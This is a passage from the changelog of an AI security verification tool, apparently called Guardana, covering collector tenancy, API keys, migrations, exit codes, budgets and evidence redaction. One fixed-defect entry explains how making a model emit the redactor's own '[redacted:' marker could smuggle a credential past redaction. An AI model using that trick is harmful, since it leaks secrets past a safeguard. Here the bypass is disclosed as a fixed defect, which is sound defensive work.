  accepted with `200` and `"duplicate": true` rather than stored again — a retry is
  not a failure and must not turn a pipeline red, and storing it twice would make
  "production got worse" answer from a duplicate. A pre-v7 agent sends no run id,
  identifies nothing, and is still stored every time.
- **`guardana-collector run list`** — the time axis, with the gate, the system and
  the environment. A run that did not say prints `unknown`, never blank.
- **A collector knows what a run verified, where it runs, and which version of
  it.** `guardana scan|probe|monitor --ai-system support-agent --environment
  production --deployment-id 2026-08-05.3`, or the same three as
  `GUARDANA_AI_SYSTEM` / `GUARDANA_ENVIRONMENT` / `GUARDANA_DEPLOYMENT_ID` so a
  pipeline sets the repository default once and one job still says it is
  production. Until now a project's history was one undifferentiated stream in
  which last night's production check sat beside a laptop experiment, and no
  question about either could be answered. The engine has carried the vocabulary
  since 0.7 and nothing had ever filled it in — that debt is closed.
- **A key may be pinned to one environment**, and then it writes and reads only
  that one: `guardana-collector key create --project acme/web --name prod-ci
  --environment production`. A run declaring a different environment is **refused**
  with `403`, never relabelled — "prefer the more specific one" would re-open
  exactly the hole the tenant rule closes. A run declaring *nothing* is labelled
  with the pin, because the credential asserted it and the run did not contradict
  it; storing it unlabelled would let a pinned key write evidence into a place it
  cannot itself read. The pin is optional on purpose: one pipeline that deploys to
  three environments needs one credential, not three.
- **`system list`, `environment list` and `deployment list`** on
  `guardana-collector`, each narrowable to a project. Systems and environments are
  *inferred from what a run names* rather than created in advance — requiring an
  administrator first would put a human step between a pipeline and its first
  report, and pipelines that fail on a missing prerequisite get commented out
  rather than fixed. The cost is a typo creating a second system, and the listing
  is what makes that mistake visible rather than silent.
- **Envelope v6** carries the deployment block; the collector accepts 2–6, so a v5
  agent keeps reporting and simply says less. Only the deployment block travels,
  never the whole run manifest: the manifest is the engine's reproducibility record
  and is versioned independently on purpose.
- **The commit is read from whatever CI this is** (`GITHUB_SHA`, `CI_COMMIT_SHA`,
  `GIT_COMMIT`, `BUILD_SOURCEVERSION`). The environment and the AI system are
  **never** guessed: a branch is not an environment and a repository is not an AI
  system, and a guessed value is one a team would build a dashboard on.
- **One collector can serve two teams.** The tenant is a **project**, a project
  belongs to an **organization**, and every API key names exactly one project.
  Until now every key a collector issued could read every finding it held, so one
  instance served one team — which is why its maturity label said `experimental`
  and why "project/environment isolation" is still unticked on the company-ready
  checklist. A cross-tenant read now returns nothing: at the store, over HTTP, per
  entity, between two organizations and between two projects of one organization,
  on **both** the in-memory and the PostgreSQL store. Those tests were written
  with the feature rather than after it, and they take the database fixture — so
  "the isolation test did not run" cannot be a green build.
- **`guardana-collector bootstrap --org acme --project web`** creates the
  organization, the project and the first key in one command, and prints the key
  once. It exists because tenancy would otherwise have taken the first run of a
  real collector from two commands to five: a security boundary added carelessly
  is how a tool anybody could run becomes a tool only its authors run. It refuses
  when that project already exists, naming `key create` instead — a command that
  quietly succeeds the second time is one somebody runs twice in a script and
  never notices issued two credentials. The granular `org create`,
  `project create`, `org rename`, `project rename` and the `--project` filter on
  `key list` are for the second team, not for the first run.
- **Migration `0003` adopts a database that already has data** rather than
  refusing to run. Pre-tenancy submissions and keys land in one organization
  called `adopted` — named for what happened, not `default`, which is a name
  nobody chose — created **only when there is something to adopt**, so a fresh
  install gets no tenant it never asked for. `org list` marks it and says it came
  from migration 0003, so an administrator who upgraded without reading a
  changelog still finds out where their history went, and `org rename` exists
  because a name a migration invented must not be permanent. Pre-existing keys
  keep working: adoption must not be a silent invalidation of a fleet of
  credentials.
- **`0003`'s rollback refuses when it would merge two tenants.** Dropping the
  tenant column on a database serving two teams would fold their evidence into
  one undifferentiated pile. It is the fourth thing the migration runner refuses
  and the only one tied to a single migration, because only this one can destroy
  an isolation boundary. The check counts the union of the submissions and the
  keys: one project in one table and another in the other is still two tenants,
  and a per-table count would see "one and one" and let the merge through. The
  down file also restores the two indexes the forward migration dropped.
- A test fails the build on any **local documentation link pointing at a file
  that does not exist**. It found one on the first run: `docs/usage-plan.md`
  pointed at a `configuration.md` that has never existed, through the whole of
  0.7 and 0.8. A reader who follows a link to nothing concludes the project is
  unmaintained, which is a cheap thing to be wrong about and an expensive
  impression to correct — and nothing else in the gate could see it.

### Fixed — found by reviewing this release's own code

- **`guardana scan` on a path that does not exist printed "✓ No findings" and
  exited `0`.** A typo'd path in a pipeline gated a build on nothing at all —
  the worst shape of false green this project has, reached with one keystroke.
  It is now a usage error (`3`), the same code `plan`, `target inspect` and
  `baseline` already used for it. An *empty* directory is still a clean pass:
  nothing to find is not nothing to look at.
- **`finding list` reported the alphabetically-largest severity, not the worst.**
  `MEDIUM` sorts above `HIGH` and `CRITICAL`, so a finding seen at both would have
  been shown as the lower one — a security tool understating its own severity,
  which is the direction that matters because nobody re-checks a finding the tool
  already called minor.
- **The environment pin is enforced by the store, not by the endpoint.** It lived
  in `POST /findings`, so any other caller of `Store.add` could have written a row
  labelled with an environment its credential may not reach — and the next caller
  is item 23's run persistence, not a person reading the file. Both stores now
  reconcile the scope's pin themselves, which is the same move as `PostgresStore`
  refusing an unscoped query: a boundary nobody can route around beats one
  everybody has to remember.
- **A saved run and the collector disagreed about which environment a run was.**
  The collector folds `Production` and `production` into one name; the agent kept
  the raw spelling, so the same run was filed under two names in two places — and
  `guardana diff` compares saved runs, so it would have surfaced as a change nobody
  made. Found by reading the artifact the command actually wrote, not the object in
  memory.
- **A well-formed key this collector never issued had no test.** Every other
  refusal did — malformed, wrong secret, revoked, expired — while the path a
  fabricated or deleted credential actually takes was only ever reached by
  accident. It now has one, verified by making an unknown key succeed. The same for
  a key whose scopes this build cannot read.
- The inventory query interpolates a column name, which was safe because of *who
  called it* — a property the next caller silently removes. It is now checked
  against the three columns it owns.
- [`docs/privacy.md`](docs/privacy.md) now states that what a run declares about
  itself — system, environment, deployment, commit and model digests — travels
  **unredacted**, and why: redaction is for attacker-influenced evidence, and
  redacting a commit would destroy the identity that makes a history answerable
  while protecting nothing. A new category of data leaving the machine has to be
  written down where a reader looks for that.

### Fixed

- **A refused submission repeats the collector's own reason** instead of always
  advising a schema-version check. A key pinned to another environment answers
  `403` and says so; telling that operator to check a schema version sends them
  after the wrong thing entirely — the same mistake as reporting a database outage
  as a rejected credential, which 0.8 fixed one layer down.
- **The documented way to report into a collector had never worked.**
  `--reporter server://https://collector.example.com` POSTed to `/`, which no
  collector serves, so every submission came back `404`, the CLI printed a
  warning, and the scan still exited `0` — a whole fleet could report nothing
  while a dashboard showed stale data as current, which is precisely the failure
  this project says matters most. The reporter now appends the collector's ingest
  route to a bare URL and leaves a URL that already names a path alone. The gate
  could not see this: the one test pairing the two captured the reporter's bytes
  with a fake transport and then posted them to `/findings` by hand, proving the
  two agreed on the *body* and nothing at all about the *path*. There is now a
  test that drives the real reporter into the real app.

### Changed

- **`Store`'s four methods take a `TenantScope` first** (`add`, `submissions`,
  `trend`, `records`). The scope lives in the signature rather than in a
  per-request repository handed out by `store.for_project(id)`: that shape makes
  it impossible to add a method without a scope, and equally possible to park an
  object holding a tenant in a module global where the next request reuses it. The
  property the shape would have bought is bought with a test instead —
  `test_no_store_method_is_unscoped` walks the protocol and fails on a fifth
  method without one. `PostgresStore` raises `UnscopedQueryError` on
  `TenantScope.unauthenticated()`, on read and on write alike, so a scope that
  belongs to nobody cannot reach durable evidence.
- **The project comes from the key, never from the envelope.** If the envelope
  named it, the runner would declare where it writes, and a credential that does
  not bound the write is not a boundary. The envelope therefore **stays at v5**
  and `guardana-core` is unchanged by the tenancy work: an agent and a collector
  still upgrade independently, and no fleet has to move in step with a collector.
  The cost is accepted and real: a team with ten projects needs ten keys in CI.
  If the envelope ever carries a project identifier, a mismatch with the key must
  be a refusal and never "prefer the more specific one".
- `guardana-collector key create` **requires `--project`** and does not guess even
  when exactly one project exists: issuing a credential against a tenant nobody
  named has the same shape as a default credential. `POST /findings` echoes the
  project it wrote into alongside the credential that wrote it.
- `guardana-collector` **honours the product's exit-code table on bad flags.**
  Argparse exits `2`; the table the rest of the tool uses says `3` for a usage
  error, and a table the tool itself does not honour is a contract a pipeline
  cannot gate on. `--help` still exits `0`.
- `store_key()` takes a `TenantScope` rather than a `project_id`: the reach of a
  key *is* a tenant scope, so the project and the optional environment pin travel
  together as one value that cannot disagree with itself.
- Environment and AI-system names are **normalized at the door** — folded to lower
  case and stripped — so `Production`, `production ` and `production` are one
  environment. Normalized rather than rejected on ingest: a collector that refused
  a submission because a label was untidy would trade a team's evidence for its
  own tidiness. The strict check lives in the CLI, where a human typed it.
- `store_key()` no longer takes `created_by`. The column exists, nothing has ever
  been able to fill it, and there are no human identities yet to fill it with — a
  parameter every caller passes `None` to is a promise the code does not keep. It
  is written by the audit log, where "which identity issued this credential" is
  the question being asked.
- The collector command is a package (`guardana.server.cli`) rather than one
  module. Migrations, tenants and keys are three responsibilities, and a file that
  grows a fourth stops being readable in review. The console entry point is
  unchanged.
- **Design documents are named for their topic, not for their date.**
  `2026-08-03-collector-persistence-design.md` is now
  `collector-persistence.md`, and the
  enterprise-readiness plan and the new tenancy design moved the same way. Four
  of the seven documents already used topic names, so this is a return to the
  convention rather than a new one. A filename that leads with a date tells a
  reader the age of a document instead of its subject, and an accepted decision
  does not expire on a schedule; the date now lives in the header beside the
  status. `docs/design/README.md` writes the convention
  down, including what each status means and why an accepted decision is
  superseded rather than rewritten.
- The enterprise-readiness plan now opens by saying it is a **historical input
  document** from 2026-08-02, largely delivered and partly reconsidered — so it
  is not mistaken for the roadmap by anyone who finds it first.
- Dependency upgrades. Development tools take a **floor** bump, because their
  version decides what the gate says: ruff `0.16.1`, mypy `2.3.0`, pre-commit
  `4.6.1`, types-pyyaml. The pre-commit ruff hook moves with it, so a local commit
  and CI lint with the same ruff.
- **Production floors are deliberately left where they are.** Dependabot proposed
  raising `fastapi>=0.115` to `>=0.141.1`, `typer>=0.12` to `>=0.27.0` and
  `psycopg[binary]>=3.2` to `>=3.3.4`. A floor should be the oldest version whose
  API is actually used; raising it to whatever resolved today narrows what every
  user may install and buys nothing. The lockfile takes the newest of all three —
  we test against them, users are not forced onto them.
- Actions: `actions/checkout` and `astral-sh/setup-uv` to v7 in CI *and* in the
  shipped composite action, and `github/codeql-action/upload-sarif` to v4 — the
  last one runs in **users'** pipelines, and v3 is on its way out.
- `ruff format` no longer touches Markdown. Ruff 0.16 began formatting Python
  blocks inside prose; its proposals here exploded a compact illustrative import
  into thirteen lines and inserted blank lines into three-line snippets. The
  formatter owns `.py`; documentation is written for a reader. A version bump must
  not silently change what the gate means, which is the same reason the lint rule
  list is curated rather than `ALL`.
- Ruff 0.16's new `PLR0917` (too many *positional* arguments) is suppressed on the
  six typer commands that already carry `PLR0913`, for the reason already written
  there: every parameter is a CLI flag typer derives from its name, and none of
  them is ever passed positionally.

## [0.8.0] - 2026-08-03

### Security — found by reviewing this release's own code

The same adversarial pass applied to the collector work and the 0.7 fixes below,
before either was pushed. Reviewing a design and reviewing the code that came out
of it find different things; so does reviewing code written an hour ago.

- **The redactor's output format was a smuggling envelope.** A second pass skips
  spans the redactor already wrote — that is what makes redacting twice idempotent
  — and it recognised `[redacted:` *anything* `]`. Evidence is the model's reply,
  so anything able to make a model emit `[redacted:` around a credential carried
  it through the redactor untouched. Only this redactor's own shape is skipped now:
  a lower-case label and an optional twelve-hex digest, into which no secret,
  address or IP fits.
- **A durable store made an unbounded read possible.** `GET /findings` fetched
  every submission and sliced in Python. The in-memory store was safe from that
  only because it forgets; PostgreSQL has no upper size, so one request became
  "load the entire finding history into memory". The bound is applied in SQL now,
  and the `Store` protocol carries it.
- **A database outage was reported as a rejected credential.** Checking a key
  against an unreachable database answered `401`, which sends a fleet off to
  rotate credentials that were fine while the agent-side warning talks about
  schema versions. It answers `503` now; `/readyz` already tells any caller
  whether the database is reachable, so the distinction leaks nothing.
- **The dashboard now refuses to mount on an authenticated collector.** It is a
  browser page that fetches its own data, and a browser cannot present a bearer
  token — so every panel would have loaded empty and an absent capability would
  have looked like a broken one.
- `has_any_key` was removed: its docstring described a use that did not exist, and
  an unused function in a security module is surface with no consumer.

### Added — a collector nobody can talk to anonymously

Second item of the collector work. Every route that carries a finding now needs an
API key. Tenancy is still absent, so every key sees everything in one collector
and pointing two teams at one instance is not yet safe — that is the next item,
and the maturity label stays **experimental** until it lands.

- **API keys for runners**, hashed at rest and shown once. A collector database is
  a list of every security finding an organisation has; a stolen backup must not
  also be a set of working credentials for the thing that produced them. There is
  no command and no endpoint that returns a key after `key create` prints it.
- **Two scopes, not one.** `ingest` writes runs, `read` browses them, and
  `key create` defaults to `ingest` alone — a CI job needs to write and never to
  browse, and one scope covering both would make every pipeline credential a full
  read of the finding history. A valid key without the scope gets `403`, not
  `401`, because a pipeline retrying its credentials forever is the wrong outcome.
- **Absence is refusal.** A collector with no keys accepts nothing, and one with no
  database — which is where keys live — refuses to start at all. Reading "no
  credentials configured" as "no credentials required" is the shape of every
  default-admin incident there has ever been. `GUARDANA_ALLOW_UNAUTHENTICATED=1`
  (or `allow_unauthenticated=True` in code) accepts an open collector, and has to
  be typed: passing a store object in code must not become the way around the
  check.
- **One message for every rejected key** — unknown, malformed, revoked, expired.
  Saying which would turn the endpoint into a way to enumerate valid prefixes.
- **`guardana-collector key create | list | revoke`**, with optional expiry.
  `last_used_at` is recorded on every accepted request, because "this key has not
  been used in four months" is the question that gets an unused credential revoked.
- **The agent carries its key** from `GUARDANA_COLLECTOR_TOKEN` — an environment
  variable and deliberately not a flag, since a credential on a command line lands
  in shell history, in `ps`, and in most CI logs. Without this the whole scheme
  would have been a collector no runner could reach.
- The guard is a per-route dependency, not path-matching middleware, and a test
  enumerates the app's own route table rather than listing paths — so a route
  added later is covered without anybody remembering the test exists.

### Added — the collector keeps what it is given

First item of the collector work. The engine still never imports it, nothing is
sent anywhere without `--reporter`, and the maturity label stays **experimental**:
there is still no authentication and no tenancy, so it must not be exposed. A
database does not make a service safe, and saying otherwise is how the label would
stop meaning anything.

- **PostgreSQL persistence** behind the same `Store` protocol the in-memory store
  implements. One parametrised contract test runs every assertion against both,
  because two implementations tested apart become two implementations that behave
  differently — and the one nobody runs locally is the one that differs in
  production. New dependency on `guardana-server` only: `psycopg[binary]`.
- **Reversible migrations, from the first row.** Numbered SQL files with a
  required down file, one transaction per migration including its own bookkeeping
  row, and a Postgres advisory lock so two replicas starting together cannot both
  apply the same version. The runner refuses three things outright: a migration
  edited after it was applied (its checksum is recorded and checked — otherwise
  two databases disagree about what version four *is* and nothing notices), a
  migration numbered below the highest applied one (a rebase accident that would
  skip it on that database forever), and a database holding a migration this build
  does not ship.
- **`guardana-collector migrate | status | rollback`**, with the same exit codes
  the rest of the tool uses. Migrating on boot is opt-in
  (`GUARDANA_MIGRATE_ON_START=1`) rather than default, because a rolling deploy
  that migrates on boot briefly runs two versions of the code against one schema.
- **Storage is chosen, never defaulted.** Without `GUARDANA_DATABASE_URL` or an
  explicit `GUARDANA_STORAGE=memory`, the collector **refuses to start** and names
  both options. An ephemeral store that is the default is an ephemeral store that
  reaches production, and it is found out on the first restart. This is "no
  default credentials", one layer down.
- **`/healthz` and `/readyz` as separate endpoints.** Readiness returns `503`
  while a migration is pending — and again after a rollback — so a rolling deploy
  does not send traffic at a schema that is not there. One endpoint answering both
  questions would make the deploy decide that.
- `deploy/docker-compose.dev.yml` for a local database, and
  [`docs/usage-collector.md`](docs/usage-collector.md).

**Contributor note.** The collector's tests need a real PostgreSQL and **skip**
without one, so changing a rule does not require running a database.
`GUARDANA_REQUIRE_POSTGRES=1` turns that skip into a failure and CI sets it: "the
isolation test did not run" reading as a green build is the same fail-open this
project refuses everywhere else, relocated into the test suite. The cross-tenant
tests land behind the same fixture.

### Security — fourteen defects in released 0.7 code

Found by an adversarial review of the *finished* 0.7 code, all under a green gate. Reviewing a design and reviewing the code that came out of it
find different things; this is the second kind, and every fix below ships with a
test that was verified by inverting the implementation and watching it fail.

- **`guardana monitor` ignored the profile's `privacy:` block entirely.** It
  printed alerts through a renderer built with no policy — which falls back to
  `full` — and forwarded them to a collector without redacting at all. `scan` and
  `probe` both redact before they emit; `monitor` is the one that runs unattended
  for hours and ships every alert somewhere central, so it was the worst of the
  three to have missed. It now builds its handler from the profile, and both exits
  are tested separately, because only one of them is visible on screen.
- **`privacy.redact_secrets: false` wrote live credentials to disk.** The switch
  took effect only at `evidence_mode: full`, so its single reachable outcome was
  the one [`docs/privacy.md`](docs/privacy.md) said was impossible. The field is
  gone from `RedactionPolicy` and the value is refused at load time with a reason
  — accepted as a key so that anyone who set it is told, rather than ignored.
- **`fail_on.fail_on_skipped` could not be set.** The gate shipped in 0.7,
  [`docs/usage-target.md`](docs/usage-target.md) showed the exact YAML, and the
  profile loader rejected the key — so the documented example was a hard error and
  the coverage-gap gate was unreachable from the only place it can be turned on. A
  test now derives the expected keys from the `FailOn` dataclass, so a field
  without a way to set it fails rather than shipping.
- **Redaction destroyed its own labels.** Patterns were applied one at a time, each
  reading the previous one's output, so the generic "token = value" pattern matched
  the *label* of the placeholder that had just replaced a secret:
  `[redacted:github-[redacted:credential-assignment:…]]`. The label is what tells
  you which key to rotate. Matches are now collected against the original text and
  spliced in once, and a placeholder claims its own span so redacting twice is
  genuinely idempotent rather than accidentally stable.

### Fixed — the rest of that review

- **`guardana run migrate` wrote a document that fails its own published schema.**
  A version-1 run without a `target_kind` became the literal `"None"`, over the
  original file, with exit `0` — the same class of defect as the one 0.7 fixed,
  in a different field. The migration now refuses what it cannot carry and writes
  nothing, and a test validates the *artifact* across every field a version-1 run
  could be missing.
- **An unreadable saved run exited `1` with a traceback.** `load_report` ran the
  migration outside its own guard, so the manifest reader's exception escaped
  through `run inspect`, `run migrate` and `diff` — reporting "a finding failed the
  policy" for a file that could not be read. All three now exit `3`.
- **The manifest never recorded the budgets in force.** `execution` describes
  itself as the limits a run was given; it carried concurrency and the timeout and
  dropped every ceiling, so a run that exited `6` said it stopped and never said
  what it hit.
- **`scan --write-baseline` exited `1` where `baseline create` exits `2`** for the
  identical situation. Nothing failed a policy — a question was left unanswered.
- **`baseline update` deleted waivers on the evidence of an incomplete scan.** The
  command decides a finding is fixed by not seeing it, and a rule that errored
  produces exactly that absence — so one broken rule removed the waiver, the reason
  a person wrote and the name of whoever approved it, printed "is fixed" and exited
  `0`. It now refuses to touch the file and exits `2`.
- **A request budget overshot under concurrency.** `reserve` counted requests that
  had come *back*, so every thread of a `--concurrency 4` probe passed the same
  check at once. It now counts claims, taken and tested inside one lock: the
  promise that a ceiling of 200 means 200 held only in the sequential case it was
  written for.
- **`guardana plan` priced rules the run would refuse.** It applied the kind, the
  policy globs and the capability check, and skipped the safety ceiling the runner
  applies. The selection is now the runner's own, called from one place.
- **`--plugins disabled` recorded no refusal.** Every other mode reports what it
  did not load; the one mode that loads no checks at all was the only one that said
  nothing, and a run with no rules whose report is silent means nothing.

### Added — while fixing the above

- `guardana monitor --plugins` / `--allow-plugin`, matching `scan` and `probe`. It
  was the one command with no way to restrict what it imported.
- `guardana plan probe --safety` / `--allow-destructive`, so a plan can describe
  the run you are actually going to make.
- `guardana scan --baseline` now names waivers that have lapsed and waivers still
  carrying the generated placeholder. Both were reported only by `baseline verify`,
  which is the command nobody runs in a pipeline — so a build went red with nothing
  on screen explaining why, and the first guess is always that the model got worse.
- Saving a run in a format `guardana diff` cannot read says so at the moment the
  file is written. `--output` advertises itself as what `diff` needs and defaults
  to human text, so the obvious command produced a file the comparison refuses and
  the user found out on the next run — the run they wanted compared.

## [0.7.0] - 2026-08-02

### Breaking

- **`ScanResult.rules_skipped` is a list of `SkippedRule`, not of strings** —
  each carries the reason, the missing capabilities, and a sentence. Use
  `result.skipped_rule_ids` where only the ids are needed. The collector envelope
  moves to **v5** to carry the same, and still accepts v2–v4.
- **The exit-code table changed.** `2` used to mean three unrelated things — a bad
  baseline file, an unreachable endpoint, an impossible comparison. It now means
  only "the result could not be established, or the comparison could not be made",
  and the rest moved: `3` invalid configuration or usage, `4` target unavailable,
  `5` internal error, `6` budget exhausted, `7` interrupted with partial evidence.
  `0` and `1` are unchanged, and everything that moved, moved between non-zero
  codes, so no pipeline turns green by accident. There is deliberately no
  compatibility mode: a flag making the same command mean different things for two
  users of one version is a worse contract than one announced break. The table is
  an importable enum (`guardana.cli.exit_codes.ExitCode`) and a test asserts it
  matches [`docs/exit-codes.md`](docs/exit-codes.md). Every command now shares it:
  `init` refusing to overwrite, `new-rule` with an unknown evaluator and an
  unreadable saved run all exit `3` rather than `1`, and `calibrate` distinguishes
  a measurement that could not be made (`2`) from one that came out over the bar
  (`1`). Reviewing the finished code is what surfaced those — the table would
  otherwise have been a contract three commands did not honour.
- **The saved-run schema is version 2.** Documents written by 0.6 still load —
  they are migrated in memory — but documents written by 0.7 are not readable by
  0.6. The root-level `summary` block is **gone**; its counts live in
  `run.result_summary`, which also carries the new `gate` and `stopped_by` fields.
  Two copies of one truth is a guarantee that they eventually disagree, and the
  copy a reader happens to trust then decides whether a build is green.
- **`RunMeta` is replaced by `RunManifest`** (`guardana.core.manifest`), and
  `RunReport.meta` by `RunReport.manifest`. Anything embedding the engine and
  reading run metadata needs the new names; the old shape carried seven fields and
  could not answer what a run cost or how it was gated.
- **A run that executed no rules now reports `indeterminate`, not a policy
  failure.** The exit code moves from `1` to `2` for that case. Both are non-zero,
  so no pipeline turns green by accident; what changes is that "nothing was
  verified" is now distinguishable from "something is wrong".

### Changed

- **Positioning: an AI security verification platform, not a model scanner.**
  Guardana verifies AI *systems* — build artifacts, deployed endpoints and agents,
  and whether the next release is worse — which is what companies actually deploy.
  README, `FEATURES.md`, `ROADMAP.md`, `CLAUDE.md`, `CONTRIBUTING.md` and
  `docs/index.md` all say the same thing now, organised around four verbs: verify
  artifacts (`scan`), verify a deployed system (`probe`), continuously re-verify
  (`monitor`), compare evidence (`diff`). MCP is a target `probe` supports, not a
  fifth mode.
- **The roadmap is ordered by company readiness, not by coverage volume.** v0.7 is
  the run manifest, budgets, redaction, stable exit codes, a persistent
  authenticated collector, containers and CI beyond GitHub — with a definition of
  company-ready as a checklist that must be ticked before the version is cut.
  Language and industry corpora move to a parallel content lane that does not gate
  platform work.
- **Maturity is stated per component, everywhere it matters.** The engine and CLI
  are beta; the collector is **experimental** — in-memory, unauthenticated, local
  evaluation only — and the README, FEATURES and its own documentation now say so
  instead of implying a team product.
- **`monitor` is described as what it is:** scheduled *active* synthetic checks. It
  does not passively inspect production traffic and does not sit inline.
- **The competitor checkbox table is gone**, replaced by "Where Guardana fits" —
  categories and honest complementarity, instead of six rows of ✅ that would need
  re-verifying every quarter to stay true.
- **The 37% figure now says what it measured.** It is Fujitsu Research's measured
  misclassification rate for *keyword-based judging* against human labels, not a
  claim about any competing tool.

### Added

- **`guardana doctor` and `guardana config validate|explain`.** `doctor` reports
  what this installation is — distribution versions and whether they agree, which
  plugins loaded and which failed, whether third-party rules are installed, and
  which settings weaken the gate — and **contacts nothing**, because a diagnostic
  that costs money is one people avoid. `config validate` fails on a bad profile
  before a pipeline pays for a probe; `config explain` prints the settings
  actually in force, defaults included, because most of a gate is defaults and an
  unseen default is one nobody checked.
  See [`docs/usage-doctor.md`](docs/usage-doctor.md).
- **`guardana baseline create|verify|update`, and waivers that expire.** A waiver
  now carries an approver and an expiry, and **an expired waiver stops waiving** —
  the finding comes back and fails the gate again. `verify` names the waivers that
  lapsed and when, so a red gate is traceable to an acceptance running out rather
  than looking like a new problem. A generated baseline is deliberately unusable
  as-is: every waiver carries placeholder text and `verify` fails while it is
  there, because a baseline nobody edited is a list of findings somebody silenced.
  `update` only ever removes waivers for findings that are fixed; accepting a risk
  stays a decision somebody makes. Version 1 baselines still load.
  See [`docs/usage-baseline.md`](docs/usage-baseline.md).
- **`--plugins all|builtins|allowlist|disabled`.** `--no-plugins` refused every
  entry point including Guardana's own, so the safe mode was also the empty mode —
  and a control that costs all your coverage is one people switch off. `builtins`
  is what most of those pipelines wanted: the reviewed rules run, nothing else is
  imported. Trust is decided by distribution name rather than entry-point name or
  module path, an entry point that cannot name its origin is treated as
  third-party, and a refused plugin is recorded in `errors` rather than dropped.
  `--no-plugins` still works as an alias for `disabled`.
- **Rules declare their impact, and runs declare what they permit.** `passive`
  reads, `active` sends prompts, `side_effecting` may make the target act;
  `--safety passive|active|side-effecting` sets the ceiling, defaulting to
  `active`. **`--allow-destructive` is a separate switch**, so raising the impact
  ceiling can never reach a destructive rule by accident — and a test asserts no
  shipped rule is destructive. Nothing shipped is `side_effecting` either: the
  agent rules drive Guardana's own tool doubles, and labelling a risk that does
  not exist yet would devalue the label for when it does.
  See [`docs/safe-testing.md`](docs/safe-testing.md).
- **`RuleMeta` gains `impact`, `destructive` and `maturity`.** Impact is derived
  for YAML rules from what they already declare, so no rule file changes and none
  can drift out of step with what it does. A gate asserts every shipped endpoint
  rule declares at least `active` — the default is `passive`, which fails safe by
  skipping rather than running, but a shipped rule silently skipped in the mode
  most people use is lost coverage nobody asked for.
- **Argument-parsing errors now exit `3`, not `2`.** An unknown option or a bad
  enum value is invalid usage: nothing ran. Leaving them at Click's default would
  have made the documented table untrue for the one class of error every command
  shares and nobody writes by hand.
- **JSON Schemas for every document Guardana emits**, under `schemas/`:
  `run-v2`, `diff-v1`, `plan-v1`. A test derives the list from the directory, so
  adding a schema without a test is impossible; each must be a valid 2020-12
  schema, carry its version in its `$id`, refuse unknown top-level fields, and
  agree with the version constant in the code.
- **Central evidence redaction.** One `EvidenceRedactor`, at one seam, between
  findings and every way they leave the process — the renderers, the collector
  envelope and baseline files. Applied by the renderer *factory*, so a format
  added later is covered without its author knowing, and there is no way to obtain
  a renderer that skips it. Evidence is **redacted by default** in every command;
  `privacy:` in `guardana.yaml` configures the mode, the patterns and the size
  bound. Secrets are removed even at `full`, which means "keep the model's words",
  never "store a live credential". Redaction announces itself in the output and
  truncation says so, because a report that looks complete and is not is the same
  dishonesty `unverified` exists to prevent. See [`docs/privacy.md`](docs/privacy.md).
- **`guardana target inspect`** — what an endpoint actually supports, as opposed
  to what it claims. Probes chat, whether the system message survives the hop,
  whether tool calls are honoured, and whether token counts come back; reports
  each as supported, unsupported or **unknown**, names the capabilities that were
  declared but not confirmed, and lists the rules the target leaves unrunnable.
  `--require chat,call_tools` exits `2` when a capability was not confirmed.
  See [`docs/usage-target.md`](docs/usage-target.md).
- **A skipped rule now records why it was skipped**, and which capability was
  missing. A bare list of ids could not tell a rule that never applied from one
  the provider cannot support — the second is a coverage hole somebody may be
  paying to avoid. `fail_on.fail_on_skipped` makes it `indeterminate`; a real
  finding still outranks it.
- **Execution budgets.** `budgets:` in `guardana.yaml` (`max_requests`,
  `max_input_tokens`, `max_output_tokens`, `max_duration`), with matching
  `--max-*` flags on `probe`. Checked **before each request**, not after each
  rule, so a ceiling of 200 means 200 requests were sent and never 201. A run
  that hits its ceiling stops, keeps what it already found, records
  `stopped_by: budget_exhausted`, exits `6`, and **never passes the gate** — a
  team cannot quiet a red build by lowering the budget until the run ends early.
  There is no `on_exhaustion` setting: two of its three proposed values differ
  only in wording, and the third would have been a switch that turns an exhausted
  budget into a pass.
- **A budget that cannot be enforced is refused up front**, with exit `3`. A token
  ceiling on a transport that reports no tokens, or any ceiling on a target that
  does not meter itself, would be a ceiling the user believes in and nothing
  watches. `Target.apply_budgets` defaults to refusing, so a third-party target
  fails loudly rather than accepting a budget it ignores.
- **`guardana diff` refuses to read truncation as improvement.** A run cut short
  has fewer findings; comparing it against a complete one now reports the
  comparison as incomplete, says which side stopped and why, and fails the gate
  before any threshold is consulted. This was the same trick as exit code `6`, one
  level further out, and the review of the design is where it surfaced.
- **`guardana plan scan|probe`** — what a run would cost, **without sending a
  single request**. Reports the rules that would run, those that would be skipped,
  a lower and upper bound on requests, and whether the plan fits its budget
  (exiting `3` if it does not). See [`docs/usage-plan.md`](docs/usage-plan.md).
- **Every rule declares its request ceiling** (`Rule.estimated_requests`, on the
  base class). A rule that declares nothing is **named in the plan**, never
  counted as free, and a plan containing one never claims to fit a budget. The
  cost gate in `guardana-rules` now measures *every* endpoint rule against its own
  declaration rather than only the agent ones it recognised by type — the pattern
  that has already cost this project once.
- **A run counts what it spends, and says so when it cannot.** `usage` in the
  manifest now carries real numbers: requests sent, tokens in and out where the
  provider reports them, and wall time. The meter sits on the **target**, not on
  the transport, so every request to a model passes through it whatever transport
  is plugged in — including a third party's.
- **Token counts come from a new optional transport protocol**
  (`UsageReportingTransport`), modelled on `ToolCallingTransport` so no existing
  transport breaks. The built-in OpenAI, Ollama and TGI paths implement it. A
  transport that does not leaves tokens **unknown**, and the manifest records
  `requests_missing_token_counts` alongside the sums so a partial bill is never
  presented as a complete one. (NVIDIA's garak closed the same feature request as
  not planned, on the grounds that token counts vary by target — which is true,
  and is an argument for recording the gap rather than reporting zero.)
- **`Target.usage()`** on the base class, defaulting to `None`. A target somebody
  else wrote reports "nobody counted", never a zero that would read as a free run.
  `ArtifactTarget` overrides it with a measured `0`, because a file scan really
  does send nothing — and the two must not print the same words.
- **Run Manifest v2 — a saved run is now evidence, not a label.** Every run
  records a run id and UTC timestamps, where it was started from (laptop, CI, and
  which provider), the software that produced it, the target with a fingerprint
  *and the fields that fingerprint covers*, the deployment it verifies, the
  configuration by digest, the limits it ran under, what it consumed, the rules
  and evaluators that did the checking, a result summary with an explicit gate,
  and the evidence policy in force. Versioned independently of the CLI, with
  [`schemas/run-v2.schema.json`](schemas/run-v2.schema.json) as the published
  contract and a test validating what Guardana writes against it.
  See [`docs/usage-run.md`](docs/usage-run.md).
- **`guardana run inspect` and `guardana run migrate`.** Read a saved run without
  re-running it, or rewrite an older one at the current schema. `inspect` prints
  **"not recorded"**, never a blank and never `0`, for anything the run did not
  measure — the two are different facts and only one of them lets you budget.
- **Older runs migrate forward in memory, at load.** A run written by 0.6 (schema
